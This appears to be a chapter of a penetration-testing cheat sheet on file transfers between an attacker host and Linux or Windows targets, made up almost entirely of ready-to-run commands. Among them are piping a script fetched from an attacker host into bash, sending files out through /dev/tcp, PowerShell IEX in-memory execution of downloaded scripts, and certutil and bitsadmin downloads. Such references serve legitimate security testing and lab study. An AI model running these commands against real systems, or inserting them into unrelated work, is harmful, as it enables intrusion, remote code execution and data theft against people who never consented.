# 08 — File Transfers — Linux & Windows

[← Back to index](README.md)

## 8.1 Serving Files from Attacker

```bash
# Python HTTP server
python3 -m http.server 8000
python3 -m http.server 8000 --directory /path/to/files

# Python HTTPS server
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes
python3 -c 'import ssl; from http.server import HTTPServer, SimpleHTTPRequestHandler; httpd = HTTPServer(("0.0.0.0", 443), SimpleHTTPRequestHandler); httpd.socket = ssl.wrap_socket(httpd.socket, keyfile="key.pem", certfile="cert.pem"); httpd.serve_forever()'

# SMB server (for Windows transfers)
impacket-smbserver share /tmp -smb2support
impacket-smbserver share /tmp -smb2support -username user -password pass

# FTP server
python3 -m pyftpdlib -p 21 -w

# netcat listener
nc -lnvp 9999 > received_file
```

## 8.2 File Transfer — Linux Target

```bash
# wget / curl
wget http://ATTACKER:8000/file -O /tmp/file
curl http://ATTACKER:8000/file -o /tmp/file
curl -s http://ATTACKER:8000/shell.sh | bash

# SCP
scp file user@TARGET:/tmp/
scp user@TARGET:/tmp/file ./

# Netcat transfer
# Attacker: nc -lnvp 9999 < file_to_send
nc ATTACKER 9999 > /tmp/received_file

# Target to Attacker 
# Target 
cat name.file > /dev/tcp/ATTACKER-IP/PORT
# Attacker
nc -lvnp PORT > name.file 

# Python one-liner download
python3 -c 'import urllib.request; urllib.request.urlretrieve("http://ATTACKER:8000/file", "/tmp/file")'

# Base64 transfer (when no network tools available)
# Attacker: base64 -w0 file.sh
echo 'BASE64STRING' | base64 -d > /tmp/file.sh
chmod +x /tmp/file.sh
```

## 8.3 File Transfer — Windows Target

```powershell
# PowerShell download
(New-Object Net.WebClient).DownloadFile('http://ATTACKER:8000/file.exe','C:\Temp\file.exe')
Invoke-WebRequest -Uri 'http://ATTACKER:8000/file.exe' -OutFile 'C:\Temp\file.exe'
iwr -useb 'http://ATTACKER:8000/file.exe' -o 'C:\Temp\file.exe'

# In-memory execution (no disk write)
IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER:8000/script.ps1')
IEX(iwr -useb 'http://ATTACKER:8000/script.ps1')

# certutil download
certutil -urlcache -split -f http://ATTACKER:8000/file.exe C:\Temp\file.exe

# Copy from SMB share
copy \\ATTACKER\share\file.exe C:\Temp\

# bitsadmin
bitsadmin /transfer job http://ATTACKER:8000/file.exe C:\Temp\file.exe
```

---

[← Prev: 07 — Client-Side Attacks](07-client-side-attacks.md) | [Next: 09 — Shells & Payloads →](10-shells-and-payloads.md)
